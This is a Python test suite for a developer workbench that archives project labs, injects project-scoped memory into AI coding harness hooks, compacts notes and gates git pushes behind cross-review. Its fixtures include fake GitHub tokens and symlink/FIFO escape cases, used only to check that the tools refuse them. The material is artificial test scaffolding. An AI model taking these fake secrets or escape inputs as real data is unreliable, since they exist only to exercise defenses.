hashlib.sha256(r.read_bytes()).hexdigest()==ab;ai=_run_ok([l,_Q9,str(d),'pkg-same'],A,capture_output=True,text=True);k=Path(ai.stdout.strip());(d/'dist'/_S61).write_bytes(h);(k/'dist').mkdir();(k/'dist'/_S61).write_bytes(h);aj=_run_t([g,'pkg-same',_H2],A);assert aj.returncode==0;assert not k.exists();a=c/'ashbreak-lab';a.mkdir();(a/_K0).write_text('# Spec\nLuma 19/75/167\n');(a/'boards').mkdir();(a/'boards'/'07-crossing.png').write_bytes(_valid_png());(a/'target'/'debug').mkdir(parents=True);(a/'target'/'debug'/'huge.rlib').write_bytes(b'X'*4096);(a/'.venv'/'bin').mkdir(parents=True);(a/'.venv'/'bin'/'python').write_text('venv');(a/'__pycache__').mkdir();(a/'__pycache__'/'x.pyc').write_bytes(b'pyc');(a/'raw.exr').write_bytes(b'EXR_FLOAT_BUFFER');(a/'depth.npy').write_bytes(b'NUMPY_ARRAY');(a/'scene.blend1').write_bytes(b'BLEND_BACKUP');(a/'scratch.tmp').write_bytes(b'TMP');_r=c/_S39;s=c/'outside-vault';b=_r/'2026-12-26-ashbreak-lab';an=_run_t([f,str(a),str(s)],A);assert an.returncode!=0 and(not s.exists());t=a/'.env';t.write_text('FOO=bar\n');ao=_run_t([f,str(a),str(b)],A);assert ao.returncode!=0 and(not b.exists());t.unlink();u=a/'boards'/'escape.png';u.symlink_to(a/_K0);_w=_run_t([f,str(a),str(b)],A);assert _w.returncode!=0 and(not b.exists());u.unlink();v=a/'pipe.fifo';os.mkfifo(v);ak=_run_t([f,str(a),str(b)],A);assert ak.returncode!=0 and(not b.exists());v.unlink();w=a/'lab_config.json';w.write_text(json.dumps({'token':'ghp_'+'Z'*30}));ap=_run_t([f,str(a),str(b)],A);assert ap.returncode==3 and(not b.exists());w.unlink();aq=_run_t([f,str(a),str(b),_C9],A);assert aq.returncode==0 and(not b.exists());al=_run_t([f,str(a),str(b)],A);assert al.returncode==0;assert(b/_K0).is_file();assert(b/'boards'/'07-crossing.png').is_file();assert not(b/'target').exists();assert not(b/'.venv').exists();assert not(b/'raw.exr').exists();assert not(b/'depth.npy').exists();x=json.loads((b/_S55).read_text());assert _K0 in x['files'];assert 'boards/07-crossing.png' in x['files'];ac=_run_t([f,str(a),str(b)],A);assert ac.returncode!=0;(a/'Measurements.md').write_text('Mean error 2.01/255\n');au=_run_t([f,str(a),str(b),_S75],A);assert au.returncode==0;assert(b/'Measurements.md').is_file()
def test_w5_canonical_project_scoped_memory_import_and_dual_harness_hooks(tmp_path:Path):
 import datetime
 import statistics
 import time

 tp = tmp_path
 l = _ec(tp)
 _inst_ok(l)
 c = _lbin(tp, "wb-memory")
 U = _lbin(tp, "memory-stale")
 f = str(tp / ".local/share/factorio-workbench/hooks/memory-inject.py")
 assert Path(c).is_file()
 b = tp / ".local/share/factorio-workbench/memory"
 status = _run_t([_lbin(tp, "wb-status")], l)
 assert status.returncode == 0
 assert ".claude" not in status.stdout
 assert str(b) in status.stdout or "memory" in status.stdout

 agy = json.loads((tp / ".gemini/config/hooks.json").read_text())
 prompt = agy["factorio-workbench-memory-prompt"]["PreInvocation"][0]
 assert prompt["command"].endswith("memory-inject.py")
 assert "factorio-workbench-memory-shell" not in agy
 hooks = json.loads((tp / ".codex/hooks.json").read_text())["hooks"]
 assert any(
     hook["command"] == f"WB_HOOK_ADAPTER=codex {f}"
     for group in hooks["UserPromptSubmit"] for hook in group["hooks"]
 )
 assert all(
     "memory-inject.py" not in hook["command"]
     for group in hooks["PreToolUse"] for hook in group["hooks"]
 )

 i = tp / "code/skyfoundry"
 m = tp / "code/factorio-mod"
 a = tp / "unrecognized-scratch"
 a.mkdir(parents=True)
 for rp in(i,m):rp.mkdir(parents=True);_g("git",str(rp),l,"init","-q","-b","main");_g("git",str(rp),l,_S31,_S50,_B3);_g("git",str(rp),l,_S31,_S52,"T");(rp/_J9).write_text("# p\n");_g("git",str(rp),l,"add",".");_g("git",str(rp),l,_S49,"-q","-m","init")
 P=tp/"orca-wt"/"skyfoundry-slice";P.parent.mkdir(parents=True);_g("git",str(i),l,_S58,"add","-q","-b","feat/slice",str(P),"main");V=_run_t([c,"add","Orphan note",_R1,"shader,pipeline"],l,cwd=str(a));assert V.returncode!=0;ab=_run_t([c,"add","Skyfoundry shader pipeline rule",_R1,"shader,pipeline,ash","--triggers",r"cargo\s+run.*--smoke",_J3,"SKYFOUNDRY_SECRET_RULE_ALPHA: clamp pre-AgX match.wgsl luma."],l,cwd=str(i));assert ab.returncode==0;ac=_run_t([c,"add","Factorio shader pipeline rule",_R1,"shader,pipeline,ash","--triggers",r"factorio-run\s+blender",_J3,"FACTORIO_SECRET_RULE_BETA: use 45-deg ortho sprite bounces."],l,cwd=str(m));assert ac.returncode==0;ad=_run_t([c,"add","Global Linux shader pipeline rule",_R1,"shader,pipeline","--global",_J3,"GLOBAL_RULE_GAMMA: never commit API keys."],l,cwd=str(a));assert ad.returncode==0;assert not list((tp/_A1).rglob("*.sqlite"));Q=_run_t([U],l);assert Q.returncode==0 and "unlinked memory file" not in Q.stdout;R=dict(l,WB_HOOK_ADAPTER=_E4);x=json.dumps({_G0:"PreInvocation","conversationId":"agy-conv-1","cwd":str(P),"lastUserInput":"tune shader pipeline ash luma in engine",});y=_run_t([f],R,input=x);assert y.returncode==0 and y.stdout.strip();W=json.loads(y.stdout);z=W["injectSteps"][0]["systemMessage"]["systemMessage"];assert _S94 in z;assert "GLOBAL_RULE_GAMMA" in z;assert _D9 not in z;K=json.dumps({_G0:_H6,"conversationId":"agy-conv-2","cwd":str(P),"toolCall":{"name":_T4,"args":{"CommandLine":"cargo run --release -- --smoke"}},});A=_run_t([f],R,input=K);assert A.returncode==0 and A.stdout.strip();q=json.loads(A.stdout);assert q["decision"]=="allow";assert _S94 in q[_Q6];assert _D9 not in q[_Q6];s=dict(l,WB_HOOK_ADAPTER=_A0);B=json.dumps({_E3:_B2,_S13:"cdx-sess-1","cwd":str(m),_A9:"tune shader pipeline ash luma in sprites",});C=_run_t([f],s,input=B);assert C.returncode==0 and C.stdout.strip();D=json.loads(C.stdout);E=D[_S87][_C6];assert D[_S87][_G0]==_B2;assert _D9 in E;assert "GLOBAL_RULE_GAMMA" in E;assert _S94 not in E;L=json.dumps({_E3:_H6,_S13:"cdx-sess-2","cwd":str(m),_S19:"Bash",_S15:{_S36:"factorio-run blender -b -P render.py"},});F=_run_t([f],s,input=L);assert F.returncode==0 and F.stdout.strip();r=json.loads(F.stdout);assert r[_S87][_G0]==_H6;assert _D9 in r[_S87][_C6];assert _S94 not in r[_S87][_C6];Y=json.dumps({_E3:_B2,_S13:"cdx-unrec","cwd":str(a),_A9:_B7,});S=_run_t([f],s,input=Y);assert S.returncode==0 and S.stdout=="";T=json.dumps({_E3:_B2,_S13:"cdx-sbx","cwd":str(i),_A9:_B7,});ae=_run_t([f],dict(s,WB_REVIEW_SANDBOX="1"),input=T);assert ae.returncode==0 and ae.stdout==""
 def _claude_slug(p:Path)->str:import re as _re;return _re.sub(_S77,"-",str(p.resolve()))
 e=tp/_D5;M=e/_claude_slug(i)/_S99;N=e/_claude_slug(m)/_S99;j=e/_claude_slug(tp/"private-taxes")/_S99
 for ld in(M,N,j):ld.mkdir(parents=True)
 (M.parent/_M2).write_text(json.dumps({"cwd":str(i.resolve())})+"\n");(N.parent/_M2).write_text(json.dumps({"cwd":str(m.resolve())})+"\n");(j.parent/_M2).write_text(json.dumps({"cwd":str((tp/"private-taxes").resolve())})+"\n");(M/_G1).write_text("---\nname: Legacy A note\ndescription: A legacy\ntype: feedback\n---\nLEGACY_FROM_SKYFOUNDRY\n",);(N/_G1).write_text("---\nname: Legacy B note\ndescription: B legacy\ntype: feedback\n---\nLEGACY_FROM_FACTORIO_MOD\n",);(j/"secret_tax.md").write_text("---\nname: Private taxes\ntype: user\n---\nNEVER_IMPORT_OUTSIDE_CODE_DIR\n",);H=sorted(p.name for p in b.glob("*.md"));O=_run_t([c,_C4,_T1],l);assert O.returncode==0;assert "feedback_collision" in O.stdout;assert "secret_tax" not in O.stdout;assert sorted(p.name for p in b.glob("*.md"))==H;ag=_run_t([c,_C4,_E9],l);assert ag.returncode==0;assert(M/_G1).is_file();assert(N/_G1).is_file();d="\n".join(p.read_text()for p in b.glob("*.md"));assert "LEGACY_FROM_SKYFOUNDRY" in d;assert "LEGACY_FROM_FACTORIO_MOD" in d;assert "NEVER_IMPORT_OUTSIDE_CODE_DIR" not in d;sys.path.insert(0,str(REPO/"lib"));import importlib;import wbconf as repo_wbconf;import wbmemory as repo_wbmemory;importlib.reload(repo_wbconf);importlib.reload(repo_wbmemory);n=_load_script("mem_inject_bench",REPO/_F2/_S71);k=tp/"bench-mem-state";k.mkdir();G=dict(repo_wbconf.DEFAULTS,name="User");t=os.environ.get(_B9);os.environ[_B9]=str(b)
 try:
  X=datetime.datetime(2026,12,26,20,0,0);af=time.perf_counter();I=n.decide({"event":_A9,_S13:"cold-0","cwd":str(i),_A9:_B7},G,str(k),X,);ah=(time.perf_counter()-af)*1000.0;assert I is not None and _S94 in I["context"];o=[]
  for idx in range(15):t0=time.perf_counter();ai=n.decide({"event":_A9,_S13:f"warm-{idx}","cwd":str(P),_A9:_B7},G,str(k),X,);o.append((time.perf_counter()-t0)*1000.0);assert ai is not None
  Z=statistics.median(o);assert Z<=10.0
 finally:
  if t is None:os.environ.pop(_B9,None)
  else:os.environ[_B9]=t
def test_w6_vault_compact_fences_ambiguity_crash_safety_and_bloat_warnings(tmp_path:Path):
 tp=tmp_path;q=_env(tp);_inst_ok(q);f=_lbin(tp,_F8);y=_lbin(tp,"vault-recall");w=_lbin(tp,_S27);assert Path(f).is_file();a=tp/_F0;a.mkdir(parents=True,exist_ok=True);l=NL.join(["- **2026-12-26 | START HERE - ROUND 33 ASH BREAK SLICE:**","  - Verify one-bay parity gate.","  ```markdown","  ## Fake Heading Inside Backtick Fence","  - **2020-01-01 | Fake older bullet inside fence**","  ```",]);m=NL.join(["- **2026-12-26 | PLAYTEST #6 CHECKPOINTS:**","  - Exported cp1..cp5 checkpoints.","  ~~~md","  ## Next session (start here)","  ### 2019-05-05 Fake subheading inside tilde fence","  ~~~",]);g=[]
 for u in("2026-12-25","2026-12-24","2026-12-23","2026-12-22","2026-12-21","2026-12-20"):s=[f"  - Round detail line {i} for {u}: "+("x"*180)for i in range(95)];g.append(f"- **{u} | Archived Round Summary ({u}):**"+NL+NL.join(s))
 k=NL.join(["## Concept Summary","","3-story vertical contraption factory over volcanic cloud sea.","","## Unrecognized Custom Studio Notes","","```rust","## Not a markdown heading inside rust fence","fn keep_exact() {}","```","- Every single byte of this custom section must survive compaction untouched.","",]);n=NL.join(["# Skygame","","**Status (2026-12-26):** Round 32 certified green.","",_S63,"",l,"",m,"",(NL+NL).join(g),"",k,]);c=a/"Skygame.md";e=a/"Skygame - History.md";c.write_text(n);assert c.stat().st_size>110_000;h=_run_t([w],q);assert h.returncode==0 and _F8 in h.stdout and "Skygame" in h.stdout;o=_run_t([y,"Skygame","--today","2026-12-26"],q);assert o.returncode==0 and _F8 in o.stdout;B=_run_t([f,"Skygame",_C9],q);assert B.returncode==0;assert c.read_text()==n;assert not e.exists();C=_run_t([f,"Skygame"],q);assert C.returncode==0;assert(a/".vault-compact.lock").is_file();b=c.read_text();assert len(b.encode("utf-8"))<15_000;assert l in b;assert m in b;assert k.strip()in b
 for u in("2026-12-25","2026-12-20"):assert f"Archived Round Summary ({u})" not in b;assert f"Archived Round Summary ({u})" in e.read_text()
 r=e.read_text();z=_run_t([f,"Skygame"],q);assert z.returncode==0;assert c.read_text()==b;assert e.read_text()==r;j=a/"SubheadProj.md";j.write_text(NL.join(["# SubheadProj","",_S63,"","### 2026-12-26 Latest milestone","- Active item.","","### 2026-12-20 Older milestone","- Archived subheading item.","","## Architecture","Preserved tail.","",]),);D=_run_t([f,"SubheadProj"],q);assert D.returncode==0;assert "2026-12-26 Latest milestone" in j.read_text();assert "2026-12-20 Older milestone" not in j.read_text();assert "2026-12-20 Older milestone" in(a/"SubheadProj - History.md").read_text();p=[NL.join(["# Dup",_S63,"- **2026-12-26 | A**","## Concept","Text","## Next session (start here) (2026-12-22)","- **2026-12-22 | B**","",]),NL.join(["# BadOrder",_S63,"- **2026-12-20 | Older first**","- **2026-12-26 | Newer second**","",]),NL.join(["# UndatedMix",_S63,"- **2026-12-26 | Dated**","- **Round 27 Visual Proof Suite (no leading ISO date)**","",]),NL.join(["# UnclosedFence",_S63,"- **2026-12-26 | Latest**","  ```python","  x = 1","- **2026-12-20 | Older**","",]),]
 for E,t in enumerate(p):af=a/f"Ambig{E}.md";af.write_text(t);ra=_run_t([f,f"Ambig{E}"],q);assert ra.returncode!=0;assert af.read_text()==t;assert not(a/f"Ambig{E} - History.md").exists()
 sys.path.insert(0,str(REPO/"lib"));import importlib;import wbvault;importlib.reload(wbvault);crash_topic=a/"CrashTest.md";d=a/"CrashTest - History.md";crash_orig=NL.join(["# CrashTest",_S63,"- **2026-12-26 | Keep me**","- **2026-12-21 | Archive me once**","## Notes","Keep notes.","",]);crash_topic.write_text(crash_orig)
 def _concurrent_mutator():crash_topic.write_text(crash_orig+"\nConcurrent user line!\n")
 x,v=wbvault.compact_project(str(tp/_A1),"CrashTest",dry_run=False,_before_write_hook=_concurrent_mutator,);assert x!=0 and "changed" in v.lower();assert "Concurrent user line!" in crash_topic.read_text();assert not d.exists();crash_topic.write_text(crash_orig)
 def _boom_after_history():raise RuntimeError("simulated power loss after History.md replace")
 try:wbvault.compact_project(str(tp/_A1),"CrashTest",dry_run=False,_after_history_write_hook=_boom_after_history,);raise AssertionError("expected RuntimeError from crash hook")
 except RuntimeError:pass
 assert d.is_file()and "Archive me once" in d.read_text();assert crash_topic.read_text()==crash_orig;A,_=wbvault.compact_project(str(tp/_A1),"CrashTest",dry_run=False);assert A==0;assert d.read_text().count("Archive me once")==1;assert "Archive me once" not in crash_topic.read_text();assert "Keep me" in crash_topic.read_text()
def test_w7_fast_bounded_wb_status_tree_cache_and_deep_mode(tmp_path:Path):
 tp=tmp_path;import hashlib;import statistics;import time;env=_env(tp);i=tp/"host-tmp";i.mkdir();env["WB_TMP_DIR"]=str(i);_inst_ok(env);e=_lbin(tp,_S27);n=_lbin(tp,"wt")
 def _mk_repo_with_origin(name:str)->tuple[Path,Path]:b=tp/"remotes"/f"{name}.git";a=tp/"code"/name;b.parent.mkdir(parents=True,exist_ok=True);a.mkdir(parents=True,exist_ok=True);_run_ok(["git","init","-q",_G5,"-b","main",str(b)],env);_g("git",str(a),env,"init","-q","-b","main");_g("git",str(a),env,_S31,_S50,_B3);_g("git",str(a),env,_S31,_S52,"T");_g("git",str(a),env,_B1,"add",_S34,str(b));(a/_H3).write_text("pub fn ok() {}\n");_g("git",str(a),env,"add",".");_g("git",str(a),env,_S49,"-q","-m","init");_g("git",str(a),dict(env,REVIEW_SKIP="seed"),"push","-q","-u",_S34,"main");_g("git",str(a),env,"fetch","-q",_S34);return a,b
 q={}
 for nm in("repo-ahead","repo-gap","repo-clean-1","repo-clean-2","repo-clean-3","repo-clean-4"):q[nm],_=_mk_repo_with_origin(nm)
 ra=q["repo-ahead"];(ra/_H3).write_text("pub fn ok() { /* unpushed */ }\n");_g("git",str(ra),env,"add",_H3);_g("git",str(ra),env,_S49,"-q","-m","local ahead commit");rg=q["repo-gap"];(rg/_S95).write_text("*.glb\n");l=b"glTF_VALID_PAYLOAD_V1";s=hashlib.sha256(l).hexdigest();(rg/"ramp.glb").write_bytes(l);(rg/_S82).write_text(f"{s}  ramp.glb\n");_g("git",str(rg),env,"add",_S95,_S82);_g("git",str(rg),env,_S49,"-q","-m","manifest gap");p=q["repo-clean-1"];(p/_Q7).write_bytes(l);(p/_S82).write_text(f"{s}  mesh.bin\n");_g("git",str(p),env,"add",_Q7,_S82);_g("git",str(p),env,_S49,"-q","-m","valid manifest");_g("git",str(p),dict(env,REVIEW_SKIP="seed"),"push","-q",_S34,"main");h=Path(_run_ok([n,_Q9,str(p),"wt-unmerged"],env,capture_output=True,text=True).stdout.strip());(h/_H3).write_text("pub fn feat() {}\n");_g("git",str(h),env,"add",_H3);_g("git",str(h),env,_S49,"-q","-m","unmerged feat");y=Path(_run_ok([n,_Q9,str(p),"wt-dirty"],env,capture_output=True,text=True).stdout.strip());(y/_H3).write_text("pub fn dirty_tracked() {}\n");r=Path(_run_ok([n,_Q9,str(p),"wt-detached"],env,capture_output=True,text=True).stdout.strip());_g("git",str(r),env,_S21,"-q","--detach","HEAD");J=Path(_run_ok([n,_Q9,str(p),"wt-shared"],env,capture_output=True,text=True).stdout.strip());C=time.perf_counter();x=_run_t([e],env);D=(time.perf_counter()-C)*1000.0;assert x.returncode==0 and D<=1500.0;z=x.stdout;a=z.splitlines();m=next((ln for ln in a if "repo-ahead" in ln),"");H=next((ln for ln in a if "repo-gap" in ln),"");o=next((ln for ln in a if "wt-unmerged" in ln),"");t=next((ln for ln in a if "wt-dirty" in ln),"");u=next((ln for ln in a if "wt-detached" in ln),"");assert _M1 in m and "fetched" in m and "needs cross-review" in m;assert "MANIFEST GAP:" in H;assert "[unmerged]" in o and "[+1, needs cross-review]" in o;assert "[1 dirty" in t;assert "[detached]" in u;A=REAL_GIT;c=tp/"git-wrap";c.mkdir();j=tp/"ls-tree-calls.log";_stub(c/"git",NL.join(["#!/bin/sh","case \"$*\" in",f"  *ls-tree*) echo \"$*\" >> {str(j)!r} ;;","esac",f"exec {A!r} \"$@\"","",]),);B=dict(env,PATH=f"{c}:{env['PATH']}");d=_run_t([e],B);assert d.returncode==0;assert not j.exists();assert "[deferred" not in d.stdout
 for E in("repo-ahead","repo-gap","wt-unmerged","wt-dirty","wt-detached"):assert E in d.stdout
 g=[]
 for _ in range(5):t0=time.perf_counter();rb=_run_t([e],env);g.append((time.perf_counter()-t0)*1000.0);assert rb.returncode==0 and "[deferred" not in rb.stdout and "repo-gap" in rb.stdout
 I=statistics.median(g);v=600.0 if os.environ.get(_R4)=="1" else 150.0;assert I<=v;F=_run_t([e],dict(env,WB_STATUS_BUDGET_MS="0"));assert F.returncode==0 and "[deferred: use --deep]" in F.stdout;(p/_Q7).write_bytes(b"CORRUPTED_ON_DISK_BYTES");b=i/_N0;b.mkdir()
 with open(b/"bake.png","wb")as f:f.write(b"\x89PNG\r\n\x1a\n"+(b"\x00"*(11*1024*1024)))
 G=i/"symlink-evil-lab";G.symlink_to(b);w=_run_t([e],env);assert _N0 not in w.stdout;k=_run_t([e,_G4],env);assert k.returncode==0;assert _Q7 in k.stdout and "sha-256" in k.stdout.lower();assert _N0 in k.stdout;assert "symlink-evil-lab" not in k.stdout
def test_hook_fastpath_latency_budgets_and_full_inventory_install_rollback(tmp_path):
 tp=tmp_path;import statistics;import time;g='/bin/dash' if os.path.isfile('/bin/dash')else '/bin/sh';b=[json.dumps({_S19:'Bash',_S15:{_S36:'git status --short && ls -la src'}}),json.dumps({_S19:'Bash',_S15:{_S36:'pytest -q tests/test_sim.py'}}),json.dumps({_S19:'Bash',_S15:{_S36:"rg -n 'AdapterInfo' crates/ && git diff --stat"}}),json.dumps({_G0:_H6,'toolCall':{'name':_T4,'args':{'CommandLine':'python3 -m unittest && echo ok'}}})]
 for f in('wait-guard.sh',_S43,_N8):
  e=str(REPO/_F2/f);subprocess.run([g,e],input=b[0],capture_output=True,text=True,check=True);d=[]
  for i in range(25):pl=b[i%len(b)];t0=time.perf_counter();r=subprocess.run([g,e],input=pl,capture_output=True,text=True);d.append((time.perf_counter()-t0)*1000.0);assert r.returncode==0 and r.stdout==''
  a=sorted(d);n=statistics.median(a);o=a[min(len(a)-1,int(0.95*len(a)))];j=15.0 if os.environ.get(_R4)=='1' else 2.5;k=30.0 if os.environ.get(_R4)=='1' else 5.0;assert n<=j;assert o<=k
 l=_env(tp);iso_codex=tp/_S60;l[_S74]=str(iso_codex);(tp/_S22).mkdir(parents=True);old_cr=tp/_S22/_S6;old_cr.write_text("#!/bin/sh\necho 'OLD_V0_CROSS_REVIEW'\n");old_cr.chmod(493);absent_before=tp/_S22/_S66;assert not absent_before.exists();ext_skill_target=tp/'external-skill-src';ext_skill_target.mkdir();(ext_skill_target/_S53).write_text('# Custom user symlinked cross-review skill\n');(tp/_S83).mkdir(parents=True);skill_link=tp/_S83/_S6;skill_link.symlink_to(ext_skill_target);(tp/_P0).mkdir(parents=True);(tp/_Q0/'GEMINI.md').write_text('# Pre-existing Gemini notes\n');(tp/_P0/_F4).write_text('{"user-hook":{"Stop":[{"command":"echo keep"}]}}\n');iso_codex.mkdir(parents=True);(iso_codex/_E0).write_text('# Pre-existing Codex notes\n')
 def _assert_pre_install_state_intact():
  assert old_cr.read_text()=="#!/bin/sh\necho 'OLD_V0_CROSS_REVIEW'\n";assert not absent_before.exists();assert skill_link.is_symlink()and os.readlink(skill_link)==str(ext_skill_target);assert(tp/_Q0/'GEMINI.md').read_text()=='# Pre-existing Gemini notes\n';assert json.loads((tp/_P0/_F4).read_text())=={'user-hook':{'Stop':[{_S36:'echo keep'}]}};assert(iso_codex/_E0).read_text()=='# Pre-existing Codex notes\n';assert not(iso_codex/_F4).exists()
 q=_run_t([str(REPO/_S5),_S70],l);assert q.returncode!=0 and 'refusing to overwrite skill' in q.stderr;_assert_pre_install_state_intact();p=tp/_S47;p.parent.mkdir(parents=True,exist_ok=True);p.write_text(json.dumps({'files':[str(old_cr)],'file_digests':{str(old_cr):__import__('hashlib').sha256(old_cr.read_bytes()).hexdigest()},_Q4:[str(skill_link)],'skill_links':{str(skill_link):str(ext_skill_target)}}));h=_run_t([str(REPO/_S5),_S70],dict(l,WB_SIMULATE_INSTALL_FAIL='mid'));assert h.returncode!=0 and 'rolling back' in h.stderr.lower();_assert_pre_install_state_intact();c=_run_t([str(REPO/_S5),_S70],dict(l,WB_SIMULATE_CHECK_FAIL='1'));assert c.returncode!=0 and 'rolling back' in c.stderr.lower();_assert_pre_install_state_intact();m=_run_t([str(REPO/_S5),_S70],l);assert m.returncode==0;assert absent_before.is_file()
def test_r01_reg(tmp_path:Path):
 c=tmp_path;import hashlib;import shutil;a=_ec(c);A=c/_S26;A.mkdir(parents=True);g=A/"keep_user_note.md";g.write_text("---\nname: Keep me\n---\nDO_NOT_DELETE\n");z=_run_t([str(REPO/_S5),_S70],dict(a,WB_SIMULATE_INSTALL_FAIL="mid"));assert z.returncode!=0;assert g.is_file()and "DO_NOT_DELETE" in g.read_text();assert not(c/_A1/"Open Threads.md").exists();_inst_ok(a);e=_lbin(c,_S6);h=_lbin(c,_S7);_j=_lbin(c,_R7);o=_lbin(c,_S66);_n=_lbin(c,_S80);ad=_lbin(c,"wt");_r=_lbin(c,_S14);_o=_lbin(c,_S76);ae=_lbin(c,_F8);af=_lbin(c,"vault-recall");hh=str(c/_S4/_N8);q=c/_S42/_B5;assert not(q/_S86).exists();assert not(q/"proc-receive").exists();_stub(c/_S22/_A0,NL.join([_S23,_S81,"sys.stdin.read()","m = os.environ.get('R1_CDX_MODE', 'ok')","if m == 'heading_blocker':","    print('Verdict: ISSUES\\n### Blocker: broken invariant at lib.rs:10')","elif m == 'bare_blocker':","    print('Verdict: ISSUES\\nBlocker\\n- unguarded unwrap at lib.rs:20')","else:","    print('Verdict: OK\\nClean.')","",]),);_stub(c/_S22/"agy",AGY_STUB);r=c/"r1-origin.git";b=c/"code"/"r1repo";b.mkdir(parents=True);_run_ok(["git","init","-q",_G5,"-b","main",str(r)],a);_g("git",str(b),a,"init","-q","-b","main");_g("git",str(b),a,_S31,_S50,_B3);_g("git",str(b),a,_S31,_S52,"T");_g("git",str(b),a,_B1,"add",_S34,str(r));(b/"a.rs").write_text("fn a() -> u32 { 1 }\n");_g("git",str(b),a,"add",".");_g("git",str(b),a,_S49,"-q","-m","c1");_g("git",str(b),dict(a,REVIEW_SKIP="seed"),"push","-q","-u",_S34,"main");(b/"a.rs").write_text("fn a() -> u32 { 2 }\n");_g("git",str(b),a,_S49,"-am","c2","-q");(b/"a.rs").write_text("fn a() -> u32 { 3 }\n");_g("git",str(b),a,_S49,"-am","c3","-q");i=c/"notes.md";i.write_text("notes\n");ao=_run_t([e,_S32,"code",_S33,"g",_S30,str(b),_S35,_S1,_S73,"3",_S84,str(i)],a);assert ao.returncode==2;_run_ok([e,_S32,"code",_S33,"empty",_S30,str(b),_S35,"HEAD..HEAD"],a,capture_output=True);al=_run_t(["git","-C",str(b),"push",_S34,"main"],a);assert al.returncode!=0;_run_ok([e,_S32,"code",_S33,"partial",_S30,str(b),_S35,_M0],a,capture_output=True);j=_run_t(["git","-C",str(b),"push",_S34,"main"],a);assert j.returncode!=0 and "does not cover remote tip" in(j.stderr+j.stdout)
 for _t in("heading_blocker","bare_blocker"):_run_ok([e,_S9,_A0,_S32,"code",_S33,"r2",_S30,str(b),_S35,_S1,_S73,"2",_S84,str(i)],dict(a,R1_CDX_MODE=_t),capture_output=True);am=_run_t(["git","-C",str(b),"push",_S34,"main"],a);assert am.returncode!=0
 _run_ok([e,_S32,"code",_S33,"full",_S30,str(b),_S35,_S1],a,capture_output=True);ag=_run_t(["git","-C",str(b),"push",_S34,"main"],a);assert ag.returncode==0;d=c/"custom-hooks";d.mkdir();_g("git",str(b),a,_S31,_S2,str(d));_stub(d/_S3,"#!/bin/sh\necho hook1\n");_run_ok([h,_S38,_S30,str(b)],a,capture_output=True);assert(d/_S8).is_file();_stub(d/_S3,"#!/bin/sh\necho hook2\n");_run_ok([h,_S38,_S30,str(b)],a,capture_output=True);assert "hook1" in(d/_S8).read_text();assert "hook2" in(d/_C2).read_text();_y=_run_t([h,_S20,_S30,str(b),_C9],a);assert _y.returncode==0 and "managed-pre-push" in(d/_S3).read_text();s=b/"nested"/"sub";s.mkdir(parents=True);B=b"BLOB_OK";(b/_N3).write_bytes(B);(b/_S69).write_text(f"{hashlib.sha256(B).hexdigest()}  asset.bin\n");_g("git",str(b),a,"add",_N3,_S69);_g("git",str(b),a,_S49,"-q","-m","add root manifest");t=_run_t([_j,_S30,str(s)],a);assert t.returncode==0 and "1 manifest" in t.stdout;f=Path(_run_ok([ad,_Q9,str(b),"sym-dist"],a,capture_output=True,text=True).stdout.strip());(f/"dist").mkdir();(f/"dist"/"only_copy.tar.gz").write_bytes(b"UNIQUE_TAR");(b/"dist").symlink_to(f/"dist");_v=_run_t([_n,"sym-dist"],a);assert _v.returncode!=0 and f.is_dir();(b/"dist").unlink();k=c/"sec-lab";k.mkdir();(k/"disguised.bin").write_text("token = ghp_"+"Q"*30+"\n");_p=_run_t([_r,str(k),str(c/_S39/"sec-out")],a);assert _p.returncode==3 and not(c/_S39/"sec-out").exists();l=c/"neg-bevy";_stub(l,NL.join([_S23,_S81,"m = os.environ['NEG_ADAPTER']","if m == 'swiftshader':","    print('INFO bevy_render::renderer: AdapterInfo { name: \"SwiftShader Device\", device_type: Cpu, driver: \"SwiftShader\", backend: Vulkan }')","elif m == 'gl_llvmpipe':","    print('INFO bevy_render::renderer: AdapterInfo { name: \"llvmpipe (LLVM 19)\", device_type: Cpu, driver: \"llvmpipe\", backend: Gl }')","elif m == 'unlabelled':","    print('AdapterInfo { name: \"llvmpipe (LLVM 19)\", device_type: Cpu, driver: \"llvmpipe\", backend: Vulkan }')","elif m == 'affinity':","    print('SMOKE_READY LP=' + os.environ.get('LP_NUM_THREADS', ''))","    print('INFO bevy_render::renderer: AdapterInfo { name: \"llvmpipe (LLVM 19)\", device_type: Cpu, driver: \"llvmpipe\", backend: Vulkan }')","",]),)
 for an in("swiftshader","gl_llvmpipe","unlabelled"):rn=_run_t([o,_S59,"--",str(l)],dict(a,NEG_ADAPTER=an));assert rn.returncode==2
 if shutil.which("taskset"):_q=str(min(os.sched_getaffinity(0)))if hasattr(os,"sched_getaffinity")else "0";u=_run_t(["taskset","-c",_q,o,_S59,"--",str(l)],dict(a,NEG_ADAPTER="affinity"));assert u.returncode==0 and "SMOKE_READY LP=1" in u.stdout
 ah=_run_t([hh],a,input=json.dumps({_S13:"r1-wt",_S19:"Bash",_S15:{_S36:"wt rm old-branch"}}));assert _S80 in json.loads(ah.stdout)[_S87][_C6];v=c/_A1/"Outside.md";v.write_text("# Outside\n## Next session (start here)\n- **2026-12-26 | A**\n- **2026-12-20 | B**\n");ai=_run_t([ae,"../Outside"],a);assert ai.returncode!=0 and "2026-12-20" in v.read_text();_i=c/_F0/"FenceRecall.md";_i.write_text("# FenceRecall\n```md\n## Next session (start here) (2099-01-01)\nFAKE\n```\n## Next session (start here) (2026-12-26)\n- REAL_ITEM\n",);m=_run_t([af,"FenceRecall","--today","2026-12-26"],a);assert m.returncode==0 and "2026-12-26" in m.stdout and "2099-01-01" not in m.stdout
 for n in("foo-bar","foo_bar"):w=c/"code"/n;w.mkdir(parents=True);_g("git",str(w),a,"init","-q","-b","main")
 import re as _re;_x=_re.sub(_S77,"-",str((c/"code"/"foo-bar").resolve()));x=c/_D5/_x/_S99;x.mkdir(parents=True);(x/"ambig.md").write_text("---\nname: Ambig\n---\nAMBIG_SECRET\n");y=_run_t([_o,_C4,_E9],a);assert y.returncode==0 and "ambiguous" in y.stderr.lower();assert not any("AMBIG_SECRET" in p.read_text()for p in A.glob("*.md"))
def test_r02_reg(tmp_path:Path):
 b=tmp_path;import importlib;import time;al=_load_script("repo_install_r2",REPO/_D8)
 for bf in("Bash(wb-run *)","Bash(wb-rm-worktree *)","Bash(wb-archive-lab *)"):assert bf not in al.CLAUDE_ALLOW
